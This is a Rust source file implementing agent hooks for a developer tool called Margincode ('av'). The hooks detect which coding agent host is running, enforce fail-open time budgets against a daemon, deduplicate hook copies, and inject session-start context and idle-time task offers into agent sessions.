//! `av hook …`: commands for agent hooks. A hook must never break the agent: every failure is one
//! line on stderr and exit code 0, and a directory without a task is silent.

use std::io::{IsTerminal, Read, Write as _};
use std::path::{Path, PathBuf};
use std::sync::OnceLock;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use margincode_core::{MAX_SUMMARY_CHARS, fit_summary, secretscan};
use regex::Regex;
use serde_json::{Value, json};
use sha2::{Digest, Sha256};

use crate::client::{CliError, Client};
use crate::containers;
use crate::footprint;
use crate::taskfile::{self, TaskFile};
use crate::waiting::{self, Offer, Told};

const DEBOUNCE_MS: u64 = 2_000;

/// Defaults for how long each hook waits on the daemon, all its requests together, before it
/// gives up and lets the agent go on: about twice the slowest answers at 100 agents at once in
/// bench/results/2026-10-30-e2-overlay/tokio/report.md (context, the pack, 7467 ms; checkpoint
/// 1926 ms; the slowest other call, record, 2133 ms). Healthy hook times alone are in
/// bench/results/2026-11-28-hooks-fail-open/.
const SESSION_START_SECS: u64 = 15;
/// For a daemon elsewhere: a sleeping workspace takes about 15 s to wake up and answer.
const SESSION_START_AWAY_SECS: u64 = 35;
/// For a look at a workspace that may have nothing to do with this folder.
const LOOK_SECS: u64 = 3;
const PRE_READ_SECS: u64 = 3;
/// It holds back every message the person sends.
const PROMPT_SECS: u64 = 3;
/// The first characters of a message that are sent to the daemon: enough for the words it is
/// searched by, not a pasted log.
const PROMPT_CHARS: usize = 2_000;
const POST_EDIT_SECS: u64 = 5;
/// One small write the daemon answers at once; a mark not sent costs a record its `outside`, not
/// the agent its time.
const OUTSIDE_SECS: u64 = 2;
/// The hosts give a session's end little time: 1.5 s in Claude Code unless the entry asks for more,
/// 1 s in Codex, which allows no more than 3.
const SESSION_END_SECS: u64 = 2;
/// Before the wait for work, and again for each later look at the backlog. Within
/// `STOP_TIMEOUT_MARGIN` with the footprint scans (`AV_FOOTPRINT_SECS`, twice).
const STOP_SECS: u64 = 10;

/// After a hook gave up because the daemon did not answer in time, the read and edit hooks on
/// this machine send it nothing for this long, so a hung daemon costs one budget per period, not
/// one per tool call. Session start and stop still ask: a pack skipped is not sent again. A
/// refused connection or an HTTP error leaves no mark.
const SKIP_SECS: u64 = 30;

fn skip_file() -> PathBuf {
    crate::local::av_home().join("hooks-unreachable.json")
}

fn skipping(base: &str) -> bool {
    std::fs::read_to_string(skip_file())
        .ok()
        .and_then(|t| serde_json::from_str::<Value>(&t).ok())
        .is_some_and(|v| {
            let now = now_ms() / 1000;
            v["url"] == base
                && v["at"]
                    .as_u64()
                    .is_some_and(|at| at <= now && now < at.saturating_add(SKIP_SECS))
        })
}

/// Runs a hook with its budget (`var`, else `default_secs`); see `SKIP_SECS` for `may_skip`.
fn budgeted(
    client: &Client,
    var: &str,
    default_secs: u64,
    may_skip: bool,
    hook: impl FnOnce(&Client),
) {
    let client = client.with_budget(Duration::from_secs(env_number(var, default_secs)));
    if may_skip && skipping(client.base()) {
        client.give_up();
    }
    hook(&client);
    if client.timed_out() {
        mark_unreachable(client.base());
    }
}

fn mark_unreachable(base: &str) {
    write_whole(
        &skip_file(),
        &json!({"url": base, "at": now_ms() / 1000}).to_string(),
    );
}

/// Whole or not at all, so another hook never reads half a file; a failure is not told.
fn write_whole(file: &Path, text: &str) {
    let (Some(dir), Some(name)) = (file.parent(), file.file_name()) else {
        return;
    };
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.subsec_nanos())
        .unwrap_or_default();
    let tmp = dir.join(format!(
        ".{}.{}.{nanos}.tmp",
        name.to_string_lossy(),
        std::process::id()
    ));
    let written = std::fs::create_dir_all(dir)
        .and_then(|()| std::fs::write(&tmp, text))
        .and_then(|()| std::fs::rename(&tmp, file));
    if written.is_err() {
        let _ = std::fs::remove_file(&tmp);
    }
}

/// When a session of each agent tool last started with notes, by the address they came from
/// (`{"codex": {"https://…": <unix seconds>}}`): for `av doctor`, and only on this computer.
fn last_notes_file() -> PathBuf {
    crate::local::av_home().join("last-notes.json")
}

fn all_last_notes() -> Value {
    std::fs::read_to_string(last_notes_file())
        .ok()
        .and_then(|t| serde_json::from_str::<Value>(&t).ok())
        .filter(Value::is_object)
        .unwrap_or_else(|| json!({}))
}

/// The tool whose session starts. Codex names itself only on later events; Claude Code always does.
fn starting_tool(input: &Value) -> Option<String> {
    let who = Who::of(input);
    let codex = host_of(input) == Host::Claude && who.model.is_some();
    who.tool.or_else(|| codex.then(|| "codex".to_owned()))
}

fn note_start(input: &Value, base: &str) {
    let Some(tool) = starting_tool(input) else {
        return;
    };
    let tool = tool.as_str();
    let mut all = all_last_notes();
    if !all[tool].is_object() {
        all[tool] = json!({});
    }
    all[tool][base] = json!(now_ms() / 1000);
    write_whole(&last_notes_file(), &all.to_string());
}

/// Seconds since a session of `tool` last started with notes from `base`.
pub fn last_notes(tool: &str, base: &str) -> Option<u64> {
    let at = all_last_notes()[tool][base].as_u64()?;
    Some((now_ms() / 1000).saturating_sub(at))
}

/// The hook's payload. Stdin gives it once, and both the login (`payload_dir`) and the hook need it.
fn hook_input() -> Value {
    static INPUT: OnceLock<Value> = OnceLock::new();
    INPUT
        .get_or_init(|| {
            let stdin = std::io::stdin();
            let mut bytes = Vec::new();
            if stdin.is_terminal() || stdin.lock().read_to_end(&mut bytes).is_err() {
                return Value::Null;
            }
            parse_payload(&String::from_utf8_lossy(&bytes))
        })
        .clone()
}

/// A host written in JavaScript that cuts a long text between the two halves of an emoji sends one
/// half as `\ud83d`, which serde_json refuses with the whole payload: that half is read as `\ufffd`.
fn parse_payload(text: &str) -> Value {
    static ESCAPE: OnceLock<Regex> = OnceLock::new();
    serde_json::from_str(text)
        .or_else(|_| {
            let escape = ESCAPE.get_or_init(|| {
                let pair = r"\\u[dD][89abAB]\w\w\\u[dD][c-fC-F]\w\w";
                Regex::new(&format!(r"{pair}|(?<half>\\u[dD][89a-fA-F]\w\w)|\\.")).unwrap()
            });
            let whole = escape.replace_all(text, |c: &regex::Captures| match c.name("half") {
                Some(_) => r"\ufffd".to_owned(),
                None => c[0].to_owned(),
            });
            serde_json::from_str(&whole)
        })
        .unwrap_or(Value::Null)
}

/// The directory the agent works in, as this hook's payload names it.
pub fn payload_dir() -> Option<PathBuf> {
    workspace_of(&hook_input())
}

/// `cwd` (Antigravity's is empty without a workspace), else the first workspace.
fn workspace_of(input: &Value) -> Option<PathBuf> {
    input["cwd"]
        .as_str()
        .filter(|cwd| !cwd.is_empty())
        .or_else(|| {
            input["workspacePaths"]
                .as_array()
                .or_else(|| input["workspace_roots"].as_array())?
                .first()?
                .as_str()
        })
        .map(PathBuf::from)
}

/// Grok Build has a `hookEventName` too, beside Claude Code's `hook_event_name`.
fn is_antigravity(input: &Value) -> bool {
    input.get("conversationId").is_some()
        || (input.get("hookEventName").is_some() && !is_grok(input))
}

fn is_grok(input: &Value) -> bool {
    input.get("hookEventName").is_some() && input.get("hook_event_name").is_some()
}

/// Every Cursor hook payload carries `cursor_version` (cursor.com/docs/hooks, "Common schema").
fn is_cursor(input: &Value) -> bool {
    input.get("cursor_version").is_some()
}

/// Whose answer format a hook prints: Claude Code's (which Codex and Grok read too),
/// Antigravity's or Cursor's.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Host {
    Claude,
    Antigravity,
    Cursor,
}

fn host_of(input: &Value) -> Host {
    if is_antigravity(input) {
        Host::Antigravity
    } else if is_cursor(input) {
        Host::Cursor
    } else {
        Host::Claude
    }
}

/// The agent tool and model a hook's session runs, sent with its context and records requests
/// so the daemon can note them (`agent_sessions`).
struct Who {
    tool: Option<String>,
    model: Option<String>,
}

impl Who {
    fn of(input: &Value) -> Who {
        let env = |k: &str| std::env::var(k).ok().filter(|v| !v.trim().is_empty());
        Who {
            tool: tool_of(
                input,
                env("AV_HOOK_TOOL").or_else(|| gemini_hook().then(|| "gemini".to_owned())),
                grok_hook(),
                env("CLAUDE_PROJECT_DIR").is_some(),
            ),
            model: model_of(input),
        }
    }

    fn add_to<'a>(&'a self, query: &mut Vec<(&'static str, &'a str)>) {
        if let Some(t) = &self.tool {
            query.push(("tool", t));
        }
        if let Some(m) = &self.model {
            query.push(("model", m));
        }
    }
}

/// Which agent tool runs the hook: `AV_HOOK_TOOL` when an integration names itself (OpenCode's
/// plugin) or Gemini CLI's environment, else Antigravity's or Cursor's payload, Grok's
/// environment, Codex's `turn_id`
/// (developers.openai.com/codex/hooks: a Codex-specific field on tool events), Claude Code's
/// `CLAUDE_PROJECT_DIR` (code.claude.com/docs/en/hooks: set for every command hook) when the
/// payload has no other host's fields, and last a `model` outside session start, which Codex
/// sends on every event and Claude Code only there. `None` when nothing tells. A guess: a Codex
/// session started from a shell that inherited `CLAUDE_PROJECT_DIR` reads as Claude Code until
/// its first tool event (`turn_id`) corrects it.
fn tool_of(input: &Value, named: Option<String>, grok: bool, claude: bool) -> Option<String> {
    if named.is_some() {
        return named;
    }
    let tool = if is_antigravity(input) {
        "antigravity"
    } else if is_cursor(input) {
        "cursor"
    } else if grok {
        "grok"
    } else if input.get("turn_id").is_some() {
        "codex"
    } else if claude && !foreign(input) {
        "claude-code"
    } else if input["model"].is_string() && input["hook_event_name"] != "SessionStart" {
        "codex"
    } else {
        return None;
    };
    Some(tool.to_owned())
}

/// Fields of Cursor's common schema besides `cursor_version`: `CLAUDE_PROJECT_DIR`, which a
/// shell can pass on, does not make such a payload Claude Code's.
fn foreign(input: &Value) -> bool {
    ["conversation_id", "generation_id", "workspace_roots"]
        .iter()
        .any(|k| input.get(k).is_some())
}

/// The model the host names in its payload: Claude Code's `model` on SessionStart, Codex's on
/// every event, Cursor's `model_id` (else its older `model`) on every event. Hosts that send
/// none get none, and Cursor's `default` or `auto` is a choice, not a model.
fn model_of(input: &Value) -> Option<String> {
    let named = |k: &str| {
        input[k]
            .as_str()
            .map(str::trim)
            .filter(|m| !m.is_empty())
            .filter(|m| !m.eq_ignore_ascii_case("default") && !m.eq_ignore_ascii_case("auto"))
    };
    named("model_id")
        .or_else(|| named("model"))
        .map(str::to_owned)
}

fn session_id_of(input: &Value) -> Option<String> {
    input["session_id"]
        .as_str()
        .or_else(|| input["conversation_id"].as_str())
        .or_else(|| input["conversationId"].as_str())
        .map(str::to_owned)
}

/// How long a claim on one event (`first_copy`) holds. The copies of one event start together;
/// a later event with the same key (a second compaction of one session) comes long after.
const ONCE_SECS: u64 = 10;

/// What identifies one event to the copies of one hook, or `None` when its payload does not
/// carry enough to tell two events apart: then the hook is not guarded. A tool call has its
/// `tool_use_id`. Cursor's `sessionStart` fires once per conversation and its `stop` has the
/// generation and loop count. Claude Code's `SessionStart` has its `source`, its
/// `UserPromptSubmit` the message, and its `Stop` the prompt and the final message.
fn once_key(sub: &str, input: &Value) -> Option<String> {
    let event = input["hook_event_name"].as_str()?.to_ascii_lowercase();
    let session = input["session_id"]
        .as_str()
        .or_else(|| input["conversation_id"].as_str())?;
    let field = |k: &str| input.get(k).map(Value::to_string);
    let what = if let Some(id) = input["tool_use_id"].as_str() {
        id.to_owned()
    } else if is_cursor(input) {
        match event.as_str() {
            "sessionstart" => String::new(),
            "stop" => format!("{}/{}", field("generation_id")?, field("loop_count")?),
            _ => return None,
        }
    } else {
        match event.as_str() {
            "sessionstart" => field("source")?,
            "userpromptsubmit" => field("prompt")?,
            "stop" => format!(
                "{}/{}/{}",
                field("prompt_id").unwrap_or_default(),
                field("stop_hook_active").unwrap_or_default(),
                field("last_assistant_message")?
            ),
            _ => return None,
        }
    };
    Some(format!("{sub}\n{session}\n{what}"))
}

/// False when another copy of this hook already took this event: the Claude Code plugin and
/// `~/.claude/settings.json` can both hold av's hooks, and Cursor runs Claude Code's hooks beside
/// its own, each copy at once. One empty file per event under `dir`, created only if absent;
/// any failure to create it runs the hook.
fn first_copy_in(dir: &Path, sub: &str, input: &Value) -> bool {
    let Some(key) = once_key(sub, input) else {
        return true;
    };
    let name: String = Sha256::digest(key.as_bytes())
        .iter()
        .take(16)
        .map(|b| format!("{b:02x}"))
        .collect();
    let path = dir.join(name);
    let claim = || {
        std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .open(&path)
    };
    if std::fs::create_dir_all(dir).is_err() {
        return true;
    }
    match claim() {
        Ok(_) => {
            prune_claims(dir);
            true
        }
        Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => {
            if age(&path).is_some_and(|a| a < Duration::from_secs(ONCE_SECS)) {
                return false;
            }
            let _ = std::fs::remove_file(&path);
            !matches!(claim(), Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists)
        }
        Err(_) => true,
    }
}

fn first_copy(sub: &str, input: &Value) -> bool {
    first_copy_in(&crate::local::av_home().join("hook-once"), sub, input)
}

fn age(path: &Path) -> Option<Duration> {
    std::fs::metadata(path)
        .ok()?
        .modified()
        .ok()?
        .elapsed()
        .ok()
}

/// Claims older than a minute are no one's any more.
fn prune_claims(dir: &Path) {
    let Ok(entries) = std::fs::read_dir(dir) else {
        return;
    };
    for entry in entries.flatten() {
        if age(&entry.path()).is_some_and(|a| a > Duration::from_secs(60)) {
            let _ = std::fs::remove_file(entry.path());
        }
    }
}

/// The files a Codex `apply_patch` call adds, updates or deletes, in patch order. Codex sends
/// the patch text as `tool_input.command`; its paths are relative to `cwd` or absolute.
fn patch_paths(input: &Value) -> Vec<PathBuf> {
    if input["tool_name"] != "apply_patch" {
        return Vec::new();
    }
    let Some(patch) = input["tool_input"]["command"].as_str() else {
        return Vec::new();
    };
    let cwd = PathBuf::from(input["cwd"].as_str().unwrap_or_default());
    patch
        .lines()
        .filter_map(|line| {
            ["*** Update File: ", "*** Add File: ", "*** Delete File: "]
                .iter()
                .find_map(|header| line.strip_prefix(header))
        })
        .map(|path| cwd.join(path.trim()))
        .collect()
}

/// The file a tool call names: `notebook_path` in Claude Code's `NotebookEdit`, `target_file` in
/// Grok's `read_file`, as the model wrote it.
fn named_file(input: &Value) -> Option<PathBuf> {
    let file = ["file_path", "notebook_path", "target_file"]
        .iter()
        .find_map(|k| input["tool_input"][k].as_str())?;
    Some(Path::new(input["cwd"].as_str().unwrap_or_default()).join(file))
}

/// The files a tool call reads or edits.
fn tool_files(input: &Value) -> Vec<PathBuf> {
    match named_file(input) {
        Some(file) => vec![file],
        None => patch_paths(input),
    }
}

/// `file` as the daemon names it, when it is under `root`.
fn repo_path(file: &Path, root: &Path) -> Option<String> {
    let path = file.strip_prefix(root).ok()?.to_str()?;
    Some(path.replace('\\', "/"))
}

fn start_dir(input: &Value) -> Option<PathBuf> {
    let args = &input["toolCall"]["args"];
    let tool_file = named_file(input)
        .or_else(|| {
            ["Path", "TargetFile", "path"]
                .iter()
                .find_map(|k| args[k].as_str())
                .map(PathBuf::from)
        })
        .or_else(|| patch_paths(input).into_iter().next());
    if let Some(dir) = tool_file.and_then(|f| f.parent().map(PathBuf::from)) {
        return Some(dir);
    }
    // Cursor runs a user hook in ~/.cursor and sends no `cwd` at session start or stop
    workspace_of(input).or_else(|| std::env::current_dir().ok())
}

fn now_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or_default()
}

/// Prints a small context pack for the task of this directory. At start-up, after a compaction
/// or after `/clear` the agent has not got what was sent under the task's session (at start-up,
/// the pack `av next` printed went to whoever ran it), so the session starts over and
/// everything is sent again. Only a resumed session keeps its ledger.
/// Then gives the task a scratch directory (`$AV_SCRATCH`, removed with the task), exports the
/// docker labels that make the task's containers part of its footprint (`$AV_DOCKER_LABELS`)
/// and, task or not, takes the footprint snapshot the Stop hook compares against (Plan 11).
/// `outside_hook`: the install that wrote this hook also has `av hook outside`, so the daemon is
/// told the session is covered (`provenance::outside_of`). `url_given`: the daemon's address came
/// from `--url` or `AV_URL`.
#[allow(clippy::too_many_arguments)]
pub fn session_start(
    client: &Client,
    url_given: bool,
    agent: &str,
    budget: u32,
    code: &str,
    map: bool,
    max_code: Option<usize>,
    outside_hook: bool,
) {
    budgeted(
        client,
        "AV_HOOK_SESSION_START_SECS",
        session_start_secs(client.base()),
        false,
        |c| {
            session_start_in(
                c,
                url_given,
                agent,
                budget,
                code,
                map,
                max_code,
                outside_hook,
            )
        },
    );
}

fn session_start_secs(base: &str) -> u64 {
    match crate::local::local_port(base) {
        Some(_) => SESSION_START_SECS,
        None => SESSION_START_AWAY_SECS,
    }
}

#[allow(clippy::too_many_arguments)]
fn session_start_in(
    client: &Client,
    url_given: bool,
    agent: &str,
    budget: u32,
    code: &str,
    map: bool,
    max_code: Option<usize>,
    outside_hook: bool,
) {
    let mut input = hook_input();
    if !first_copy("session-start", &input) || !starts_here(&mut input) {
        return;
    }
    prune_session_files();
    let home = crate::local::av_home();
    let conversation = session_id_of(&input);
    if let Some(c) = &conversation
        && outside_hook
        && matches!(input["source"].as_str(), Some("startup" | "clear"))
    {
        begin_seen(&home, c);
    }
    let seen = conversation.and_then(|c| vouched(&home, &c));
    let host = host_of(&input);
    let dir = start_dir(&input);
    let start = dir.clone();
    let found = dir.as_deref().and_then(taskfile::find);
    let session =
        session_id_of(&input).or_else(|| found.as_ref().map(|(_, tf)| tf.session.clone()));
    let task_ws_root = found
        .as_ref()
        .and_then(|(dir, _)| dir.parent()?.parent().map(Path::to_path_buf));
    let mut lines = Vec::new();
    let mut offer = None;
    let mut got_notes = false;
    let mut shown = Vec::new();
    let tool = Who::of(&input).tool;
    let shows = tool.as_deref() == Some("claude-code");
    if let Some((dir, tf)) = found {
        let task = tf.task.clone();
        got_notes = collect_pack(
            client,
            &input,
            host != Host::Claude,
            &dir,
            tf,
            budget,
            code,
            map,
            max_code,
            outside_hook.then_some(seen.as_deref()),
            &mut lines,
        );
        if let Some(scratch) = scratch_dir(client, &dir) {
            if let Some(line) = announce_scratch(&scratch) {
                lines.push(line);
            }
            if let Some(line) = announce_labels(&task, agent) {
                lines.push(line);
            }
            // in the task's own workspace (the check the scratch dir passed), cargo or not: the
            // snippet finds a cargo workspace per command, and the Stop hook may hand this
            // session a Rust task after a Python one
            export_target_dir();
        }
    } else if let Some(dir) = dir.as_deref() {
        let off = client.given_up().is_some();
        let via = Via::of(client, url_given, dir);
        // OpenCode holds the first prompt for this hook, in unrelated folders too
        let quick = (via == Via::Integration && crate::local::local_port(client.base()).is_none())
            .then(|| {
                let left = client.budget_left().unwrap_or_default();
                client.with_budget(left.min(Duration::from_secs(LOOK_SECS)))
            });
        match crate::local::known_repo(quick.as_ref().unwrap_or(client), dir) {
            Ok(Some((root, repo))) => {
                let ledger = session
                    .as_deref()
                    .map(|s| memory_ledger(s, input["source"].as_str()));
                let pack = PackArgs {
                    budget,
                    code,
                    map,
                    max_code,
                    input: &input,
                };
                got_notes = collect_memory_pack(client, &repo, ledger.as_deref(), pack, &mut lines);
                if let Some(session) = &session {
                    remember_memory_start(client, session, &root, &repo, input["source"].as_str());
                }
                offer = offer_waiting(client, agent, &repo, &input);
                if got_notes
                    && shows
                    && attended()
                    && !matches!(input["source"].as_str(), Some("resume" | "compact"))
                {
                    shown.extend(crate::checks::at_start(client, &repo));
                }
            }
            missing if !off => lines.extend(no_memory(client, dir, via, missing.err())),
            _ => {}
        }
    }
    if got_notes
        && let Some(dir) = &dir
        && let Some((person, agent)) = refused_key(client, &input, dir)
    {
        shown.push(person);
        lines.push(agent);
    }
    match offer {
        Some(offer) if shows => {
            lines.push(offer.agent);
            shown.push(offer.person);
        }
        offer => lines.extend(offer.map(|o| o.agent_tells)),
    }
    if let Some(line) = dir
        .as_deref()
        .and_then(|d| crate::send::stuck(client.base(), d))
    {
        lines.push(line);
    }
    let lines = within(lines, HOOK_CHARS);
    match host {
        // Gemini CLI would show plain text to the person, and not to its model
        Host::Claude if is_grok(&input) || tool.as_deref() == Some("gemini") => {
            if !lines.is_empty() {
                println!(
                    "{}",
                    context_output(&input, "SessionStart", &lines.join("\n"))
                );
            }
        }
        Host::Claude if shows && !shown.is_empty() => println!(
            "{}",
            json!({"systemMessage": shown.join("\n"), "hookSpecificOutput": {
                "hookEventName": "SessionStart", "additionalContext": lines.join("\n")}})
        ),
        Host::Claude => {
            for line in lines {
                println!("{line}");
            }
        }
        _ if lines.is_empty() => println!("{{}}"),
        Host::Antigravity => println!(
            "{}",
            json!({"injectSteps": [{"systemMessage": {"systemMessage": lines.join("\n")}}]})
        ),
        Host::Cursor => println!("{}", json!({"additional_context": lines.join("\n")})),
    }
    if got_notes {
        note_start(&input, client.base());
    }
    if let Some(dir) = &dir {
        crate::send::follow(client.base(), dir);
        crate::checks::follow(client, dir);
    }
    if let Some(session) = session {
        snapshot_footprint(client, &session, start.as_deref(), task_ws_root);
    }
}

/// Claude Code shows an agent at most this many characters of a hook's output, and of a longer one
/// only the first 2,000.
const HOOK_CHARS: usize = 10_000;

/// `lines`, without the later ones that would take the whole over `max` characters. All of them when
/// the first is over it alone.
fn within(lines: Vec<String>, max: usize) -> Vec<String> {
    let chars = |l: &String| l.chars().count() + 1;
    if lines.first().is_some_and(|l| chars(l) > max) {
        return lines;
    }
    let mut left = max;
    (lines.into_iter())
        .filter(|l| {
            let fits = chars(l) <= left;
            left -= if fits { chars(l) } else { 0 };
            fits
        })
        .collect()
}

/// Grok Build shows its model nothing of a SessionStart hook, runs that hook beside the first
/// tool call and in `grok -p` not at all (1.0.122). What a PreToolUse hook says reaches the model
/// with the call's result, so there a session starts at its first tool call, once.
fn starts_here(input: &mut Value) -> bool {
    if !is_grok(input) {
        return true;
    }
    if input["hook_event_name"] != "PreToolUse" {
        return false;
    }
    let Some(told) = session_id_of(input).map(|s| session_file(&s, "briefed")) else {
        return false;
    };
    if let Some(dir) = told.parent() {
        let _ = std::fs::create_dir_all(dir);
    }
    input["source"] = json!("startup");
    std::fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .open(told)
        .is_ok()
}

/// A session of an agent its person opened for their own work: not one that was given a name
/// (`av watch`, a runner), nor Claude Code with nobody at it (`claude -p`).
fn attended() -> bool {
    !agent_named() && std::env::var("CLAUDE_CODE_SESSION_ATTENDED").map_or(true, |v| v != "0")
}

/// When this computer last asked whether a tool's key is refused (`{"codex": <unix seconds>}`).
fn key_asked_file() -> PathBuf {
    crate::local::av_home().join("key-asked.json")
}

/// The hooks sign in by themselves, so a session gets its notes while the tool's own av tools are
/// refused and nothing it learns is kept. Says so to the person and the agent. Asked once a day a
/// tool, whatever the answer was.
fn refused_key(client: &Client, input: &Value, dir: &Path) -> Option<(String, String)> {
    const DAY_SECS: u64 = 86_400;
    let starts = !matches!(input["source"].as_str(), Some("resume" | "compact"));
    if !starts || !attended() || client.given_up().is_some() {
        return None;
    }
    let tool = starting_tool(input)?;
    let now = now_ms() / 1000;
    let mut asked = std::fs::read_to_string(key_asked_file())
        .ok()
        .and_then(|t| serde_json::from_str::<Value>(&t).ok())
        .filter(Value::is_object)
        .unwrap_or_else(|| json!({}));
    if asked[&tool]
        .as_u64()
        .is_some_and(|at| now.saturating_sub(at) < DAY_SECS)
    {
        return None;
    }
    let left = client.budget_left().unwrap_or_default();
    let quick = client.with_budget(left.min(Duration::from_secs(LOOK_SECS)));
    let answer = crate::doctor::key_refused(&quick, &tool, dir)?;
    asked[&tool] = json!(now);
    write_whole(&key_asked_file(), &asked.to_string());
    let (name, repair) = answer?;
    let person = format!(
        "Margincode: {name}'s key was refused, so its av tools save nothing it learns. Repair: \
         `{repair}`, then start {name} again."
    );
    let allowed = if saves_with_tool(input) {
        ", once it may run outside the sandbox"
    } else {
        ""
    };
    let agent = format!(
        "{person} Tell the user. Until then, save with `av record` in the shell{allowed}: it has \
         its own key."
    );
    Some((person, agent))
}

/// `AV_HOOK_WAITING=0`: nothing about waiting tasks is said here.
fn tells_waiting() -> bool {
    std::env::var("AV_HOOK_WAITING").map_or(true, |v| v.trim() != "0")
}

/// What a session that starts without a task says about the ones that wait.
fn offer_waiting(client: &Client, agent: &str, repo: &str, input: &Value) -> Option<Offer> {
    let starts = !matches!(input["source"].as_str(), Some("resume" | "compact"));
    if !starts || !attended() || !tells_waiting() || client.given_up().is_some() {
        return None;
    }
    let left = client.budget_left().unwrap_or_default();
    let quick = client.with_budget(left.min(Duration::from_secs(LOOK_SECS)));
    match waiting::look(&quick, agent, repo, "av-start") {
        Ok(found) => waiting::at_start(&found, repo, &Told::here()),
        Err(e) => {
            eprintln!("av: hook session-start: {e}");
            None
        }
    }
}

/// How long an idle window looks for new tasks. The agent then reads its conversation again, and
/// Anthropic keeps that ready for an hour on a subscription, for five minutes with an API key
/// (code.claude.com/docs/en/prompt-caching); later the question would cost many times as much.
const IDLE_SECS: u64 = 50 * 60;
const IDLE_API_KEY_SECS: u64 = 4 * 60;
const IDLE_EVERY_SECS: u64 = 20;
/// After ten minutes: less often, and behind a window that was used since.
const IDLE_LATER_SECS: u64 = 60;
/// Claude Code still writes the end of a turn after its Stop hooks started.
const IDLE_SETTLE_SECS: u64 = 3;
/// What `av hook idle` exits with to wake the window; the installed command turns it into the 2
/// Claude Code waits for. An `av` without this hook exits 2 by itself.
pub const WAKE: i32 = 10;

fn idle_off_file() -> PathBuf {
    crate::local::av_home().join("no-idle-questions")
}

/// `av hook idle --off` and `--on`.
pub fn idle_switch(on: bool) -> std::io::Result<()> {
    let file = idle_off_file();
    if !on {
        std::fs::create_dir_all(crate::local::av_home())?;
        return std::fs::write(file, "");
    }
    match std::fs::remove_file(file) {
        Err(e) if e.kind() != std::io::ErrorKind::NotFound => Err(e),
        _ => Ok(()),
    }
}

/// In the background of an idle Claude Code window without a task: waits for a task that nobody
/// here was told of. True, with the question for the agent on stderr, when there is one: Claude
/// Code then wakes the agent (`asyncRewake`), which asks its person. It asks once per task, and in
/// one window not again until its person has said something. It ends when the window is used.
pub fn idle(client: &Client, agent: &str) -> bool {
    let input = hook_input();
    let with_key = [
        "ANTHROPIC_API_KEY",
        "CLAUDE_CODE_USE_BEDROCK",
        "CLAUDE_CODE_USE_VERTEX",
    ]
    .iter()
    .any(|k| std::env::var_os(k).is_some_and(|v| !v.is_empty()));
    let limit = env_number(
        "AV_HOOK_IDLE_SECS",
        if with_key {
            IDLE_API_KEY_SECS
        } else {
            IDLE_SECS
        },
    );
    // the variable came after `asyncRewake` (2.1.292 has both, 2.1.233 only the hook): without it
    // this may be a Claude Code, or another tool that reads its settings, that waits for the hook
    let here = std::env::var("CLAUDE_CODE_SESSION_ATTENDED").is_ok_and(|v| v == "1")
        && Who::of(&input).tool.as_deref() == Some("claude-code");
    if limit == 0
        || !here
        || !attended()
        || !tells_waiting()
        || idle_off_file().exists()
        || input["source"] == "compact"
        || !first_copy("idle", &input)
    {
        return false;
    }
    let (Some(session), Some(dir)) = (session_id_of(&input), start_dir(&input)) else {
        return false;
    };
    if taskfile::find(&dir).is_some() || crate::local::checkout_root(&dir).is_none() {
        return false;
    }
    // the answer to the question ends in a Stop too, a continued one; so does one that another
    // Stop hook asked for, which is no reason to be quiet
    let asked = session_file(&session, "asked");
    if !continued(&input) {
        let _ = std::fs::remove_file(&asked);
    } else if asked.exists() {
        return false;
    }

    let started = Instant::now();
    let every = env_number("AV_HOOK_IDLE_EVERY_SECS", IDLE_EVERY_SECS).max(1);
    let client = client.in_background();
    std::thread::sleep(Duration::from_secs(IDLE_SETTLE_SECS.min(every)));
    let conversation = input["transcript_path"].as_str().map(PathBuf::from);
    let now = || conversation.as_deref().and_then(last_written);
    let before = now();
    let mut repo = None;
    loop {
        let pause = match started.elapsed().as_secs() {
            0..600 => every,
            _ => every.max(IDLE_LATER_SECS),
        };
        std::thread::sleep(Duration::from_secs(pause));
        if started.elapsed().as_secs() >= limit || now() != before || window_closed() {
            return false;
        }
        let client = client.with_budget(Duration::from_secs(STOP_SECS));
        if repo.is_none() {
            repo = match crate::local::known_repo(&client, &dir) {
                Ok(Some((_, repo))) => Some(repo),
                Ok(None) => return false,
                Err(_) => None, // out of reach, or asleep: it is asked again
            };
        }
        let Some(repo) = &repo else { continue };
        let Ok(found) = waiting::look(&client, agent, repo, "av-idle") else {
            continue;
        };
        if now() != before {
            return false;
        }
        if let Some(question) = waiting::while_idle(&found, &Told::here()) {
            let noted = asked.parent().map_or(Ok(()), std::fs::create_dir_all);
            let _ = noted.and_then(|()| std::fs::write(&asked, ""));
            eprintln!("{question}");
            return true;
        }
    }
}

/// When `file` was last written, and its size: that a conversation went on, never what it says.
fn last_written(file: &Path) -> Option<(SystemTime, u64)> {
    let meta = file.metadata().ok()?;
    Some((meta.modified().ok()?, meta.len()))
}

/// Whether the Claude Code that started this hook is gone, for one that could not end its hooks.
#[cfg(unix)]
fn window_closed() -> bool {
    let pid = std::env::var("CLAUDE_PID")
        .ok()
        .and_then(|p| p.parse().ok());
    // SAFETY: signal 0 sends nothing, it only asks whether the process exists
    pid.is_some_and(|pid: i32| pid > 0 && unsafe { libc::kill(pid, 0) } != 0)
}

#[cfg(not(unix))]
fn window_closed() -> bool {
    false
}

/// How a hook outside a task came to its daemon's address. Hooks run in every folder of the
/// account, and a session in one that has nothing to do with av is told nothing.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Via {
    /// The login bound to the folder.
    Login,
    /// `--url` or `AV_URL`.
    Given,
    /// `AV_URL` from OpenCode's config, set by its plugin (`AV_HOOK_TOOL`) in every folder.
    Integration,
    /// Nothing names one: the daemon of this machine.
    Default,
}

impl Via {
    fn of(client: &Client, url_given: bool, dir: &Path) -> Via {
        if crate::login::is_bound_to(dir, client.base()) {
            Via::Login
        } else if !url_given {
            Via::Default
        } else if std::env::var_os("AV_HOOK_TOOL").is_some() {
            Via::Integration
        } else {
            Via::Given
        }
    }
}

/// Outside a task, in a folder without a project: why its session starts without memory, in one
/// line for the agent. `failed`: the daemon did not answer or refused; else it has no project of
/// this folder. `None` where nothing says the folder has to do with av.
